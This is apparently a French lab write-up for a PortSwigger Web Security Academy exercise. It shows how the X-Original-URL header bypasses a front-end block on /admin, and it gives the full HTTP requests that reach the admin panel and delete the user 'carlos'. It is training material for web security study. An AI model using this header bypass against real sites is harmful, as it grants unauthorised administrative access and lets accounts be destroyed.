---
icon: user-lock
---

# Contournement du contrôle d’accès basé sur l’URL

### URL-based access control can be circumvented

{% embed url="https://portswigger.net/web-security/access-control/lab-url-based-access-control-can-be-circumvented" %}

Dans cet exercice, le site possède un panneau d’administration situé à **/admin**, officiellement bloqué par un filtre frontal qui empêche tout accès externe.\
Cependant, l’application back-end utilise un framework qui reconnaît l’en-tête **X-Original-URL**, permettant ainsi de contourner la restriction.

<figure><img src="../../.gitbook/assets/{A7EE16C1-9554-4C45-AF00-1074A5C6D75A}.png" alt=""><figcaption></figcaption></figure>

#### **Analyse et exploitation**

En tentant d’accéder directement à **/admin**, l’accès est refusé.\
Pour contourner ce filtrado, il suffit d’intercepter une requête (par exemple vers la racine `/`) et d’y ajouter l’en-tête suivant :

```http
X-Original-URL: /admin
```

Exemple de requête modifiée :

```http
GET / HTTP/2
Host: 0adf00fa0339fdd982870b6700ac0038.web-security-academy.net
Cookie: session=zZPNq7xgRqmex89AnUMQRWEzngZl7ShX
X-Original-Url: /admin
```

Le serveur back-end interprète cet en-tête et renvoie **200 OK**, donnant accès au panneau d’administration.

<figure><img src="../../.gitbook/assets/{8FE7CDD7-816E-47B7-9341-32307CEB2D1A}.png" alt=""><figcaption></figcaption></figure>

#### **Suppression de l’utilisateur**

Pour supprimer l’utilisateur **carlos**, on forge une nouvelle requête en redirigeant l’URL interne grâce au même en-tête :

```http
GET /?username=carlos HTTP/2
Host: 0adf00fa0339fdd982870b6700ac0038.web-security-academy.net
Cookie: session=zZPNq7xgRqmex89AnUMQRWEzngZl7ShX
X-Original-Url: /admin/delete
```

La suppression est alors effectuée avec succès.
